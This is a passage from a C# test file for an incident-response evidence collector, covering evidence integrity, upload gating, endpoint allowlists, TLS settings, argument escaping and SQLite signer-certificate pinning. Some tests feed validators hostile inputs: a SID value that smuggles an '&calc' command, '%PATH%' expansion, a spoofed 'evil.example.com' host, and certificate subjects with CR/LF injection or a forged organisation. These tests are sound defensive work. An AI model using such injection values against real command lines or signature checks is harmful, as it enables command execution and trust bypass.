                    string.Equals(loaded.OverallStatus, "partial", StringComparison.OrdinalIgnoreCase);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool MemoryCollectors_run_policy_writes_skipped_sidecars_without_tools()
        {
            string dir = CreateTempDir("IRCollectStrictMemory_");
            try
            {
                MemoryAcquisitionCollector.Collect(dir, true);
                MemoryAnalysisCollector.Collect(dir, true);
                MemoryAcquisitionRecord acquisition = MemoryAcquisitionRecord.TryLoad(
                    Path.Combine(dir, ArtifactNames.MemoryAcquisitionJson));
                MemoryAnalysisRecord analysis = MemoryAnalysisRecord.TryLoad(
                    Path.Combine(dir, ArtifactNames.MemoryAnalysisJson));

                return acquisition != null &&
                    analysis != null &&
                    string.Equals(acquisition.Status, "skipped", StringComparison.OrdinalIgnoreCase) &&
                    string.Equals(analysis.Status, "skipped", StringComparison.OrdinalIgnoreCase) &&
                    (acquisition.Detail ?? "").IndexOf("ForensicStrict", StringComparison.Ordinal) >= 0 &&
                    (analysis.Detail ?? "").IndexOf("ForensicStrict", StringComparison.Ordinal) >= 0 &&
                    string.IsNullOrEmpty(acquisition.ToolPath) &&
                    string.IsNullOrEmpty(analysis.ToolPath);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool CollectionResult_profile_skip_sets_coverage_gap()
        {
            var result = new Collector.CollectionResult
            {
                FailedSteps = new List<string>(),
                CoverageReport = new CollectionCoverageReport
                {
                    OverallStatus = "partial",
                    SkippedByProfile = new List<string> { CollectionImpactPolicy.MemoryAcquisitionStep },
                    Steps = new List<CollectionCoverageStep>()
                }
            };
            return result.HasCoverageGaps && !result.HasErrors;
        }

        private static bool ZipUpload_gate_uses_run_profile_ForensicStrict_even_if_settings_Standard()
        {
            var cfg = new ConfigManager();
            cfg.Set("CollectionModeProfile", CollectionModeProfileHelper.Standard);
            return CollectionModeProfileHelper.BlocksOutboundZipUploadForLocalCollectRun(CollectionModeProfileHelper.ForensicStrict, cfg) &&
                !CollectionModeProfileHelper.BlocksOutboundZipUpload(cfg);
        }

        private static bool ZipUpload_gate_run_Standard_not_blocked_when_settings_ForensicStrict()
        {
            var cfg = new ConfigManager();
            cfg.Set("CollectionModeProfile", CollectionModeProfileHelper.ForensicStrict);
            return !CollectionModeProfileHelper.BlocksOutboundZipUploadForLocalCollectRun(CollectionModeProfileHelper.Standard, cfg) &&
                !CollectionModeProfileHelper.BlocksOutboundZipUploadForLocalCollectRun("", cfg) &&
                CollectionModeProfileHelper.BlocksOutboundZipUpload(cfg);
        }

        private static bool ZipUpload_gate_null_run_falls_back_to_settings_ForensicStrict()
        {
            var cfg = new ConfigManager();
            cfg.Set("CollectionModeProfile", CollectionModeProfileHelper.ForensicStrict);
            return CollectionModeProfileHelper.BlocksOutboundZipUploadForLocalCollectRun(null, cfg) &&
                CollectionModeProfileHelper.BlocksOutboundZipUpload(cfg);
        }

        private static bool Dashboard_loaded_case_profiles_line_mixed()
        {
            var list = new List<string> { CollectionModeProfileHelper.Standard, CollectionModeProfileHelper.ForensicStrict, null };
            string line = CollectionModeProfileHelper.FormatDashboardLoadedCollectionProfilesLine(list);
            return line.IndexOf("Mixed", StringComparison.Ordinal) >= 0 &&
                line.IndexOf("ForensicStrict", StringComparison.Ordinal) >= 0 &&
                line.IndexOf("Standard", StringComparison.Ordinal) >= 0 &&
                line.IndexOf("lack recorded profile", StringComparison.Ordinal) >= 0;
        }

        private static bool Dashboard_loaded_case_profiles_line_all_unlabeled()
        {
            var list = new List<string> { null, null };
            string line = CollectionModeProfileHelper.FormatDashboardLoadedCollectionProfilesLine(list);
            return line.IndexOf("not recorded", StringComparison.Ordinal) >= 0;
        }

        private static bool Dashboard_loaded_case_profiles_line_single()
        {
            var list = new List<string> { CollectionModeProfileHelper.TriageFast };
            string line = CollectionModeProfileHelper.FormatDashboardLoadedCollectionProfilesLine(list);
            return line.IndexOf("Loaded case collection profiles: TriageFast", StringComparison.Ordinal) >= 0 &&
                line.IndexOf("Mixed", StringComparison.Ordinal) < 0;
        }

        private static bool Collector_output_collision_preserves_existing_evidence()
        {
            string work = CreateTempDir("IRCollectOutputCollision_");
            try
            {
                string outputDir = Path.Combine(work, "IR_Output_CASE-1");
                string zipPath = Path.Combine(work, "CASE-1.zip");
                string shaPath = zipPath + ".sha256";
                Directory.CreateDirectory(outputDir);
                string marker = Path.Combine(outputDir, "existing.txt");
                File.WriteAllText(marker, "existing", new UTF8Encoding(false));
                byte[] originalZip = new byte[] { 1, 2, 3, 4 };
                File.WriteAllBytes(zipPath, originalZip);
                File.WriteAllText(shaPath, "old-hash", new UTF8Encoding(false));

                bool targetsRejected = false;
                try { Collector.ValidateCollectionOutputTargets(outputDir, zipPath, shaPath); }
                catch (IOException) { targetsRejected = true; }

                string source = Path.Combine(work, "source");
                Directory.CreateDirectory(source);
                File.WriteAllText(Path.Combine(source, "new.txt"), "new", new UTF8Encoding(false));
                // A taken ZIP name is never overwritten: the package is published under the next free name.
                bool packRejected = Collector.PackDir(source, zipPath).ZipPath != zipPath;

                bool shaPublishRejected = false;
                try { Collector.WriteNewTextAtomic(shaPath, "new-hash"); }
                catch (IOException) { shaPublishRejected = true; }

                string claimedDirectory = Path.Combine(work, "claimed");
                Collector.CreateCollectionOutputDirectory(claimedDirectory).Dispose();
                bool directoryClaimRejected = false;
                try { Collector.CreateCollectionOutputDirectory(claimedDirectory); }
                catch (IOException) { directoryClaimRejected = true; }

                return targetsRejected && packRejected && shaPublishRejected && directoryClaimRejected &&
                    File.ReadAllText(marker) == "existing" &&
                    File.ReadAllBytes(zipPath).SequenceEqual(originalZip) &&
                    File.ReadAllText(shaPath) == "old-hash";
            }
            finally
            {
                TryDeleteDir(work);
            }
        }

        private static bool EvidenceManifest_rejects_reparse_attributes()
        {
            return EvidenceManifest.IsRejectedReparsePoint(FileAttributes.ReparsePoint) &&
                EvidenceManifest.IsRejectedReparsePoint(FileAttributes.Directory | FileAttributes.ReparsePoint) &&
                !EvidenceManifest.IsRejectedReparsePoint(FileAttributes.Normal) &&
                !EvidenceManifest.IsRejectedReparsePoint(FileAttributes.Directory);
        }

        private static bool EvidenceManifest_missing_root_is_incomplete()
        {
            EvidenceManifestResult manifest = EvidenceManifest.HashFolder(
                Path.Combine(Path.GetTempPath(), "IRCollectMissingEvidence_" + Guid.NewGuid().ToString("N")));
            return manifest != null && !manifest.IsComplete && manifest.Warnings.Any(x =>
                x.IndexOf("missing", StringComparison.OrdinalIgnoreCase) >= 0);
        }

        private static bool AnalyzeFolder_source_change_is_rejected_before_fact_build()
        {
            string dir = CreateTempDir("IRCollectEvidenceMutation_");
            CaseData c = null;
            try
            {
                string path = Path.Combine(dir, ArtifactNames.ProcessListCsv);
                string header = "PID,Name,Path,CommandLine,StartTime,User,SHA256,SignatureStatus,Signer,PPID,SessionId,ThreadCount,WorkingSetSize\r\n";
                string before = header + "100,good.exe,C:\\Temp\\good.exe,,,,,,,,,,,\r\n";
                string after = header + "100,evil.exe,C:\\Temp\\evil.exe,,,,,,,,,,,\r\n";
                if (before.Length != after.Length) return false;
                File.WriteAllText(path, before, new UTF8Encoding(false));
                c = CaseManager.LoadCaseFromFolder(dir);
                File.WriteAllText(path, after, new UTF8Encoding(false));

                try
                {
                    FactStoreBuildCoordinator.Build(c, false, false);
                    return false;
                }
                catch (InvalidDataException ex)
                {
                    return ex.Message.IndexOf("changed after", StringComparison.OrdinalIgnoreCase) >= 0;
                }
            }
            finally
            {
                if (c != null) CaseManager.RemoveCase(c);
                TryDeleteDir(dir);
            }
        }

        private static bool AnalyzeFolder_missing_source_is_rejected_before_fact_build()
        {
            string dir = CreateTempDir("IRCollectEvidenceMissing_");
            string moved = dir + "_moved";
            CaseData c = null;
            try
            {
                File.WriteAllText(Path.Combine(dir, ArtifactNames.ProcessListCsv),
                    "PID,Name,Path\r\n100,good.exe,C:\\Temp\\good.exe\r\n", new UTF8Encoding(false));
                c = CaseManager.LoadCaseFromFolder(dir);
                Directory.Move(dir, moved);

                try
                {
                    FactStoreBuildCoordinator.Build(c, false, false);
                    return false;
                }
                catch (InvalidDataException ex)
                {
                    return ex.Message.IndexOf("no longer available", StringComparison.OrdinalIgnoreCase) >= 0;
                }
            }
            finally
            {
                if (c != null) CaseManager.RemoveCase(c);
                TryDeleteDir(dir);
                TryDeleteDir(moved);
            }
        }

        private static bool AnalyzeFolder_preexisting_fact_store_is_not_trusted()
        {
            string dir = CreateTempDir("IRCollectUntrustedDb_");
            CaseData c = null;
            try
            {
                File.WriteAllText(Path.Combine(dir, ArtifactNames.SystemInfoTxt),
                    "Hostname: DB-TEST\r\n", new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(dir, ArtifactNames.FactStoreDb),
                    "not-a-trusted-cache", new UTF8Encoding(false));
                c = CaseManager.LoadCaseFromFolder(dir);
                return c.FactStore == null &&
                    string.Equals(c.FactStoreFreshnessStatus, "untrusted_source", StringComparison.Ordinal) &&
                    c.LoadWarnings.Any(x => x.IndexOf("not trusted", StringComparison.OrdinalIgnoreCase) >= 0);
            }
            finally
            {
                if (c != null) CaseManager.RemoveCase(c);
                TryDeleteDir(dir);
            }
        }

        private static bool AnalyzeFolder_uac_preexisting_fact_store_is_not_trusted()
        {
            string dir = CreateTempDir("IRCollectUacUntrustedDb_");
            CaseData c = null;
            try
            {
                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-08-16 01:02:03 +0000 INF Operating system: linux\r\n" +
                    "2026-08-16 01:02:03 +0000 INF Hostname: UAC-DB-TEST\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(dir, ArtifactNames.FactStoreDb),
                    "not-a-trusted-cache", new UTF8Encoding(false));

                c = CaseManager.LoadCaseFromFolder(dir);
                return c.UacEvidence != null && c.UacEvidence.IsUac && c.FactStore == null &&
                    string.Equals(c.FactStoreFreshnessStatus, "untrusted_source", StringComparison.Ordinal) &&
                    c.LoadWarnings.Any(x => x.IndexOf("fact_store.db", StringComparison.OrdinalIgnoreCase) >= 0 &&
                        x.IndexOf("not trusted", StringComparison.OrdinalIgnoreCase) >= 0);
            }
            finally
            {
                if (c != null) CaseManager.RemoveCase(c);
                TryDeleteDir(dir);
            }
        }

        private static bool AnalyzeArchive_preexisting_fact_store_is_not_trusted()
        {
            string dir = CreateTempDir("IRCollectUntrustedArchiveDb_");
            CaseData c = null;
            try
            {
                string zip = Path.Combine(dir, "case.zip");
                using (FileStream fs = new FileStream(zip, FileMode.Create, FileAccess.Write, FileShare.None))
                using (var archive = new ZipArchive(fs, ZipArchiveMode.Create))
                {
                    ZipArchiveEntry systemInfo = archive.CreateEntry(ArtifactNames.SystemInfoTxt, CompressionLevel.Fastest);
                    using (var writer = new StreamWriter(systemInfo.Open(), new UTF8Encoding(false)))
                        writer.Write("Hostname: ARCHIVE-DB-TEST\r\n");
                    ZipArchiveEntry database = archive.CreateEntry(ArtifactNames.FactStoreDb, CompressionLevel.Fastest);
                    using (var writer = new StreamWriter(database.Open(), new UTF8Encoding(false)))
                        writer.Write("not-a-trusted-cache");
                }

                c = CaseManager.LoadCase(zip);
                return c.FactStore == null &&
                    string.Equals(c.FactStoreFreshnessStatus, "untrusted_source", StringComparison.Ordinal) &&
                    c.LoadWarnings.Any(x => x.IndexOf("not trusted", StringComparison.OrdinalIgnoreCase) >= 0);
            }
            finally
            {
                if (c != null) CaseManager.RemoveCase(c);
                TryDeleteDir(dir);
            }
        }

        private static bool CorrelationCsvHelper_large_file_records_load_warning()
        {
            string dir = CreateTempDir("IRCollectLargeCsv_");
            try
            {
                string path = Path.Combine(dir, "large.csv");
                using (var stream = new FileStream(path, FileMode.Create, FileAccess.Write, FileShare.None))
                    stream.SetLength(100L * 1024L * 1024L + 1L);

                CorrelationCsvHelper.ResetDiagnostics();
                List<Dictionary<string, string>> rows = CorrelationCsvHelper.ReadCsv(path);
                var c = new CaseData();
                FactStore.AppendCsvDiagnostics(c);
                return rows.Count == 0 && c.LoadWarnings.Any(x =>
                    x.IndexOf("exceeds 100 MiB", StringComparison.OrdinalIgnoreCase) >= 0);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool CorrelationCsvHelper_row_limit_boundary_is_stable()
        {
            return !CorrelationCsvHelper.ExceedsRowLimit(500000) &&
                CorrelationCsvHelper.ExceedsRowLimit(500001);
        }

        private static bool CollectionExitCode_distinguishes_errors_gaps_and_success()
        {
            var success = new Collector.CollectionResult
            {
                FailedSteps = new List<string>(),
                CoverageReport = new CollectionCoverageReport()
            };
            var error = new Collector.CollectionResult
            {
                FailedSteps = new List<string> { "MFT" },
                CoverageReport = new CollectionCoverageReport()
            };
            var gap = new Collector.CollectionResult
            {
                FailedSteps = new List<string>(),
                CoverageReport = new CollectionCoverageReport { PartialSteps = 1 }
            };
            return Program.GetCollectionExitCode(null) == 1 &&
                Program.GetCollectionExitCode(success) == 0 &&
                Program.GetCollectionExitCode(error) == 2 &&
                Program.GetCollectionExitCode(gap) == 4;
        }

        private static bool AnalysisClis_output_failure_returns_nonzero()
        {
            string work = CreateTempDir("IRCollectCliOutput_");
            string a = Path.Combine(work, "a");
            string b = Path.Combine(work, "b");
            try
            {
                Directory.CreateDirectory(a);
                Directory.CreateDirectory(b);
                File.WriteAllText(Path.Combine(a, ArtifactNames.SystemInfoTxt), "Hostname: CLI-A\r\n", new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(b, ArtifactNames.SystemInfoTxt), "Hostname: CLI-B\r\n", new UTF8Encoding(false));
                var output = new StringWriter(CultureInfo.InvariantCulture);
                int analyze = AnalysisCli.Run(a, work, output);
                int correlate = CorrelationCli.Run(new List<string> { a, b }, work, null, output);
                int graph = GraphCli.Run("Path", "C:\\Temp\\none.exe", 1, work,
                    new List<string> { a }, output);
                return analyze != 0 && correlate != 0 && graph != 0 &&
                    output.ToString().IndexOf("not written", StringComparison.OrdinalIgnoreCase) >= 0;
            }
            finally
            {
                CaseManager.CleanupAll();
                TryDeleteDir(work);
            }
        }

        private static bool GraphCli_max_depth_rejects_non_positive_or_non_numeric()
        {
            int depth;
            bool okOne = GraphCli.TryParseMaxDepth("1", out depth) && depth == 1;
            bool okThree = GraphCli.TryParseMaxDepth(" 3 ", out depth) && depth == 3;
            string[] invalid = { null, "", "  ", "0", "-1", "+2", "two", "2.5", "1e2", "99999999999" };
            foreach (string text in invalid)
            {
                if (GraphCli.TryParseMaxDepth(text, out depth) || depth != 0)
                    return false;
            }
            return okOne && okThree;
        }

        private static string CreateTempDir(string prefix)
        {
            string dir = Path.Combine(Path.GetTempPath(), prefix + Guid.NewGuid().ToString("N"));
            Directory.CreateDirectory(dir);
            return dir;
        }

        private static void WriteEventLogCsv(string path, IEnumerable<string[]> rows)
        {
            var sb = new StringBuilder();
            sb.AppendLine("TimeCreated,EventId,LevelDisplayName,ProviderName,Computer,UserId,TaskDisplayName,Message,EventData");
            foreach (string[] row in rows)
            {
                for (int i = 0; i < row.Length; i++)
                {
                    if (i > 0) sb.Append(",");
                    sb.Append(CsvUtils.EscapeField(row[i] ?? ""));
                }
                sb.AppendLine();
            }
            File.WriteAllText(path, sb.ToString(), new UTF8Encoding(false));
        }

        private static string[] BuildEventLogRow(string timeCreated, string eventId, string providerName, string message, string eventData)
        {
            return new[]
            {
                timeCreated ?? "",
                eventId ?? "",
                "Information",
                providerName ?? "",
                "HOST01",
                "",
                "",
                message ?? "",
                eventData ?? ""
            };
        }

        private static bool EndpointGovernance_empty_allowlist_blocks()
        {
            return !EndpointGovernance.IsEndpointAllowed("https://example.com/a", "") &&
                !EndpointGovernance.IsEndpointAllowed("https://example.com/a", "   ");
        }

        private static bool EndpointGovernance_prefix_allows_child_path()
        {
            const string allow = "https://api.example.com/v1";
            return EndpointGovernance.IsEndpointAllowed("https://api.example.com/v1/chat", allow) &&
                EndpointGovernance.IsEndpointAllowed("https://api.example.com/v1", allow) &&
                !EndpointGovernance.IsEndpointAllowed("https://api.example.com/v2/chat", allow);
        }

        private static bool EndpointGovernance_different_host_rejected()
        {
            return !EndpointGovernance.IsEndpointAllowed("https://evil.example.com/v1/a", "https://api.example.com/v1");
        }

        private static bool EndpointGovernance_path_case_mismatch_rejected()
        {
            const string allow = "https://api.example.com/API/v1";
            return !EndpointGovernance.IsEndpointAllowed("https://api.example.com/api/v1/chat", allow) &&
                EndpointGovernance.IsEndpointAllowed("https://api.example.com/API/v1/chat", allow);
        }

        private static bool Security_ResolveSystemTool_absolute_under_system32()
        {
            string sys = Environment.SystemDirectory ?? "";
            if (string.IsNullOrEmpty(sys)) return false;
            string reg = Collector.CommandHelper.ResolveSystemTool("reg");
            if (!Path.IsPathRooted(reg)) return false;
            if (reg.IndexOf(sys, StringComparison.OrdinalIgnoreCase) != 0) return false;
            try
            {
                string wmic = Collector.CommandHelper.ResolveSystemTool("wmic");
                if (wmic.IndexOf(Path.Combine(sys, "wbem"), StringComparison.OrdinalIgnoreCase) < 0) return false;
                if (!File.Exists(wmic)) return false;
            }
            catch (FileNotFoundException)
            {
                // WMIC removed on some current Windows builds; reg resolution is sufficient for this gate.
            }
            return File.Exists(reg);
        }

        private static bool Security_ResolveSystemTool_rejects_unknown()
        {
            bool threw = false;
            try { Collector.CommandHelper.ResolveSystemTool("calc"); }
            catch (ArgumentException) { threw = true; }
            return threw;
        }

        private static bool Security_DefaultDllImportSearchPaths_system32()
        {
            var attrs = typeof(Program).Assembly.GetCustomAttributes(
                typeof(System.Runtime.InteropServices.DefaultDllImportSearchPathsAttribute), false);
            if (attrs == null || attrs.Length == 0) return false;
            var a = (System.Runtime.InteropServices.DefaultDllImportSearchPathsAttribute)attrs[0];
            return a.Paths == System.Runtime.InteropServices.DllImportSearchPath.System32;
        }

        private static bool Security_EndpointGovernance_rejects_remote_http()
        {
            const string allow = "http://example.com/";
            return !EndpointGovernance.IsEndpointAllowed("http://example.com/x", allow);
        }

        private static bool Security_EndpointGovernance_allows_loopback_http()
        {
            const string allow = "http://127.0.0.1:8080/";
            return EndpointGovernance.IsEndpointAllowed("http://127.0.0.1:8080/x", allow);
        }

        private static bool Security_OutboundTls_excludes_legacy()
        {
            IList<string> names = OutboundTlsHelper.GetEnabledProtocolNamesForTest();
            if (names == null) return false;
            if (!names.Contains("Tls12")) return false;
            // TLS 1.3 is not requested: on hosts whose SChannel lacks it, the handshake fails without a fallback.
            if (OutboundTlsHelper.ComputePreferredProtocols() != SecurityProtocolType.Tls12) return false;
            foreach (string bad in new string[] { "Ssl3", "Tls", "Tls11", "Tls13" })
            {
                if (names.Contains(bad)) return false;
            }
            return true;
        }

        private static bool Security_OutboundTls_protocol_acceptance_predicate()
        {
            if (!OutboundTlsHelper.ProtocolSelectionIsAcceptable(SecurityProtocolType.Tls12)) return false;
            if (OutboundTlsHelper.ProtocolSelectionIsAcceptable(SecurityProtocolType.Ssl3 | SecurityProtocolType.Tls12)) return false;
            if (OutboundTlsHelper.ProtocolSelectionIsAcceptable(SecurityProtocolType.Tls)) return false;
            return true;
        }

        private static bool Security_RegistrySid_validator()
        {
            if (!RegistrySidHelper.IsValidLoadedUserSid("S-1-5-18")) return false;
            if (!RegistrySidHelper.IsValidLoadedUserSid("S-1-5-21-1-2-3-1001")) return false;
            if (RegistrySidHelper.IsValidLoadedUserSid(".DEFAULT")) return false;
            if (RegistrySidHelper.IsValidLoadedUserSid(@"S-1-5-21-1..\x")) return false;
            if (RegistrySidHelper.IsValidLoadedUserSid("S-1-5-%PATH%")) return false;
            if (RegistrySidHelper.IsValidLoadedUserSid("S-1-5-21\"&calc")) return false;
            return true;
        }

        private static bool Security_EscapeArgForCmd_rejects_percent()
        {
            bool threw = false;
            try { Collector.CommandHelper.EscapeArgForCmd("S-1-5-%PATH%"); }
            catch (ArgumentException) { threw = true; }
            return threw;
        }

        private static bool Security_QuoteProcessArgument_follows_argv_rules()
        {
            Func<string, string, bool> eq = (input, expected) =>
                string.Equals(Collector.CommandHelper.QuoteProcessArgument(input), expected, StringComparison.Ordinal);
            return eq(null, "\"\"") &&
                eq("", "\"\"") &&
                eq(@"HKLM\SYSTEM", @"HKLM\SYSTEM") &&
                eq(@"C:\Out Dir\a.hiv", "\"C:\\Out Dir\\a.hiv\"") &&
                eq(@"C:\Out Dir\", "\"C:\\Out Dir\\\\\"") &&
                eq("a\"b c", "\"a\\\"b c\"") &&
                eq("x\\\"y z", "\"x\\\\\\\"y z\"");
        }

        // DER-encoded signer subjects of two official SQLite.Interop.dll builds (1.0.115.5 and 1.0.114.0).
        // The CN ("Joseph" / "Joe") and the attribute order differ between the two certificates.
        private const string SqliteSignerSubject2021Der =
            "MIHwMRgwFgYDVQQPDA9CdXNpbmVzcyBFbnRpdHkxEzARBgsrBgEEAYI3PAIBAxMCVVMxFzAVBgsrBgEEAYI3PAIBAhMGT3JlZ29uMRIwEAYDVQQFEwkzNjQ2MTctOTYxCzAJBgNVBAYTAlVTMQ8wDQYDVQQIEwZPcmVnb24xEjAQBgNVBAcTCUJlYXZlcnRvbjEvMC0GA1UEChMmTWlzdGFjaGtpbiBTeXN0ZW1zIChKb3NlcGggTWlzdGFjaGtpbikxLzAtBgNVBAMTJk1pc3RhY2hraW4gU3lzdGVtcyAoSm9zZXBoIE1pc3RhY2hraW4p";
        private const string SqliteSignerSubjectEvDer =
            "MIHqMRMwEQYLKwYBBAGCNzwCAQMTAlVTMRcwFQYLKwYBBAGCNzwCAQITBk9yZWdvbjEYMBYGA1UEDwwPQnVzaW5lc3MgRW50aXR5MRIwEAYDVQQFEwkzNjQ2MTctOTYxCzAJBgNVBAYTAlVTMQ8wDQYDVQQIEwZPcmVnb24xEjAQBgNVBAcTCUJlYXZlcnRvbjEsMCoGA1UEChMjTWlzdGFjaGtpbiBTeXN0ZW1zIChKb2UgTWlzdGFjaGtpbikxLDAqBgNVBAMTI01pc3RhY2hraW4gU3lzdGVtcyAoSm9lIE1pc3RhY2hraW4p";

        private const string PinnedSubjectTail =
            "OID.2.5.4.5=364617-96, OID.1.3.6.1.4.1.311.60.2.1.2=Oregon, OID.1.3.6.1.4.1.311.60.2.1.3=US";

        private static byte[] EncodeSubject(string distinguishedName)
        {
            return new System.Security.Cryptography.X509Certificates.X500DistinguishedName(distinguishedName).RawData;
        }

        private static bool Security_Sqlite_signer_pin_matches_official_certs_only()
        {
            if (!FactStorePersistence.MatchesSqliteSignerPin(Convert.FromBase64String(SqliteSignerSubject2021Der))) return false;
            if (!FactStorePersistence.MatchesSqliteSignerPin(Convert.FromBase64String(SqliteSignerSubjectEvDer))) return false;
            if (!FactStorePersistence.MatchesSqliteSignerPin(EncodeSubject(
                "CN=Mistachkin Systems (Test), OID.2.5.4.10=Mistachkin Systems (Test), " + PinnedSubjectTail)))
                return false;

            var rejected = new List<byte[]>
            {
                null,
                new byte[0],
                new byte[] { 0x30, 0x05, 0x31 }, // truncated
                EncodeSubject("CN=Some Vendor, OID.2.5.4.10=Some Vendor"),
                // Right organisation, wrong registration number.
                EncodeSubject("OID.2.5.4.10=Mistachkin Systems (X), OID.2.5.4.5=999999-99, OID.1.3.6.1.4.1.311.60.2.1.2=Oregon, OID.1.3.6.1.4.1.311.60.2.1.3=US"),
                // Right registration number, other organisation.
                EncodeSubject("OID.2.5.4.10=Evil Corp, " + PinnedSubjectTail),
                // Same number in another jurisdiction.
                EncodeSubject("OID.2.5.4.10=Mistachkin Systems (X), OID.2.5.4.5=364617-96, OID.1.3.6.1.4.1.311.60.2.1.2=Delaware, OID.1.3.6.1.4.1.311.60.2.1.3=US"),
                // Missing jurisdiction country.
                EncodeSubject("OID.2.5.4.10=Mistachkin Systems (X), OID.2.5.4.5=364617-96, OID.1.3.6.1.4.1.311.60.2.1.2=Oregon"),
                // A second O or SERIALNUMBER, including inside a multi-valued RDN, must not satisfy the pin.
                EncodeSubject("OID.2.5.4.10=Evil Corp, OID.2.5.4.10=Mistachkin Systems (X), " + PinnedSubjectTail),
                EncodeSubject("CN=x + OID.2.5.4.10=Evil Corp, OID.2.5.4.10=Mistachkin Systems (X), " + PinnedSubjectTail),
                EncodeSubject("OID.2.5.4.10=Mistachkin Systems (X), OID.2.5.4.5=364617-96 + OID.2.5.4.5=1, OID.1.3.6.1.4.1.311.60.2.1.2=Oregon, OID.1.3.6.1.4.1.311.60.2.1.3=US"),
                // Case matters: the organisation prefix is compared ordinally.
                EncodeSubject("OID.2.5.4.10=mistachkin systems (X), " + PinnedSubjectTail),
                // Text injection: a CN carrying CR/LF and the pinned "attributes" as text, with no real ones.
                EncodeSubject("CN=\"x\r\nO=Mistachkin Systems\r\nSERIALNUMBER=364617-96\r\nOID.1.3.6.1.4.1.311.60.2.1.2=Oregon\r\nOID.1.3.6.1.4.1.311.60.2.1.3=US\""),
                // Even with the real attributes present, a control character anywhere makes the subject unreadable.
                EncodeSubject("CN=\"x\r\ny\", OID.2.5.4.10=Mistachkin Systems (X), " + PinnedSubjectTail),
            };
            foreach (byte[] subject in rejected)
            {
                if (FactStorePersistence.MatchesSqliteSignerPin(subject)) return false;
            }

            // DER reader branches: BMPString and IA5String values decode; non-minimal OID arcs, unsupported string
            // types, and trailing bytes make the name unreadable.
            List<KeyValuePair<string, string>> attrs;
            // SEQUENCE { SET { SEQUENCE { OID 2.5.4.3, BMPString "AB" } } }
            if (!X500NameReader.TryRead(new byte[] { 0x30, 0x0F, 0x31, 0x0D, 0x30, 0x0B, 0x06, 0x03, 0x55, 0x04, 0x03, 0x1E, 0x04, 0x00, 0x41, 0x00, 0x42 }, out attrs)) return false;
            if (X500NameReader.SingleValue(attrs, X500NameReader.OidCommonName) != "AB") return false;
            // IA5String "ab"
            if (!X500NameReader.TryRead(new byte[] { 0x30, 0x0D, 0x31, 0x0B, 0x30, 0x09, 0x06, 0x03, 0x55, 0x04, 0x03, 0x16, 0x02, 0x61, 0x62 }, out attrs)) return false;
            if (X500NameReader.SingleValue(attrs, X500NameReader.OidCommonName) != "ab") return false;
            // Non-minimal OID arc (0x80 padding) is rejected.
            if (X500NameReader.TryRead(new byte[] { 0x30, 0x0E, 0x31, 0x0C, 0x30, 0x0A, 0x06, 0x04, 0x55, 0x04, 0x80, 0x03, 0x13, 0x02, 0x61, 0x62 }, out attrs)) return false;
            // TeletexString (0x14) is not accepted.
            if (X500NameReader.TryRead(new byte[] { 0x30, 0x0D, 0x31, 0x0B, 0x30, 0x09, 0x06, 0x03, 0x55, 0x04, 0x03, 0x14, 0x02, 0x61, 0x62 }, out attrs)) return false;
            // Trailing byte after the Name is rejected.
            if (X500NameReader.TryRead(new byte[] { 0x30, 0x0D, 0x31, 0x0B, 0x30, 0x09, 0x06, 0x03, 0x55, 0x04, 0x03, 0x13, 0x02, 0x61, 0x62, 0x00 }, out attrs)) return false;
            // Odd-length BMPString is rejected.
            if (X500NameReader.TryRead(new byte[] { 0x30, 0x0C, 0x31, 0x0A, 0x30, 0x08, 0x06, 0x03, 0x55, 0x04, 0x03, 0x1E, 0x01, 0x41 }, out attrs)) return false;

            // Root pin: only the DigiCert roots of the official chains.
            if (!FactStorePersistence.IsPinnedSqliteSignerRoot("DDFB16CD4931C973A2037D3FC83A4D7D775D05E4")) return false;
            if (!FactStorePersistence.IsPinnedSqliteSignerRoot("5fb7ee0633e259dbad0c4c9ae6d38f1a61c7dc25")) return false;
            if (FactStorePersistence.IsPinnedSqliteSignerRoot(null)) return false;
            if (FactStorePersistence.IsPinnedSqliteSignerRoot("")) return false;
            if (FactStorePersistence.IsPinnedSqliteSignerRoot("0000000000000000000000000000000000000000")) return false;
            return true;
        }

        private static bool Security_Sqlite_interop_file_version_floor()
        {
            if (!FactStorePersistence.MeetsSqliteInteropFileVersionFloor(1, 0, 118, 0)) return false;
            if (!FactStorePersistence.MeetsSqliteInteropFileVersionFloor(1, 0, 119, 0)) return false;
            if (!FactStorePersistence.MeetsSqliteInteropFileVersionFloor(2, 0, 0, 0)) return false;
            if (FactStorePersistence.MeetsSqliteInteropFileVersionFloor(1, 0, 115, 5)) return false;
            if (FactStorePersistence.MeetsSqliteInteropFileVersionFloor(1, 0, 117, 99)) return false;
            if (FactStorePersistence.MeetsSqliteInteropFileVersionFloor(0, 0, 0, 0)) return false;
            if (FactStorePersistence.MeetsSqliteInteropFileVersionFloor(-1, 0, 0, 0)) return false;
            return true;
        }

        private static bool Security_Signature_revocation_unknown_is_not_revoked()
        {
            // Soft-fail applies only to "could not determine revocation"; a revoked certificate is never accepted.
            if (!SignatureHelper.IsRevocationUnknown(SignatureHelper.CRYPT_E_REVOCATION_OFFLINE)) return false;
            if (!SignatureHelper.IsRevocationUnknown(SignatureHelper.CRYPT_E_NO_REVOCATION_CHECK)) return false;
            if (!SignatureHelper.IsRevocationUnknown(SignatureHelper.CERT_E_REVOCATION_FAILURE)) return false;
            if (SignatureHelper.IsRevocationUnknown(SignatureHelper.CRYPT_E_REVOKED)) return false;
            if (SignatureHelper.IsRevocationUnknown(0)) return false;
            if (SignatureHelper.IsRevocationUnknown(0x800B0100)) return false; // TRUST_E_NOSIGNATURE
            // An unsigned file is never trusted for code loading.
            string dir = CreateTempDir("IRCollectSigCodeLoad_");
            try
            {
                string fake = Path.Combine(dir, "unsigned.dll");
                File.WriteAllBytes(fake, new byte[] { 0x4D, 0x5A, 0, 0 });
                SignatureHelper.CodeLoadSignature sig = SignatureHelper.VerifyForCodeLoad(fake);
                if (sig.Trusted) return false;
                if (SignatureHelper.VerifyForCodeLoad(Path.Combine(dir, "missing.dll")).Trusted) return false;

                // A Windows binary with an embedded signature: when trusted, the chain is read from WinVerifyTrust
                // (signer first, root last), and its Microsoft root is not one of the pinned SQLite roots.
                string system = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), "kernel32.dll");
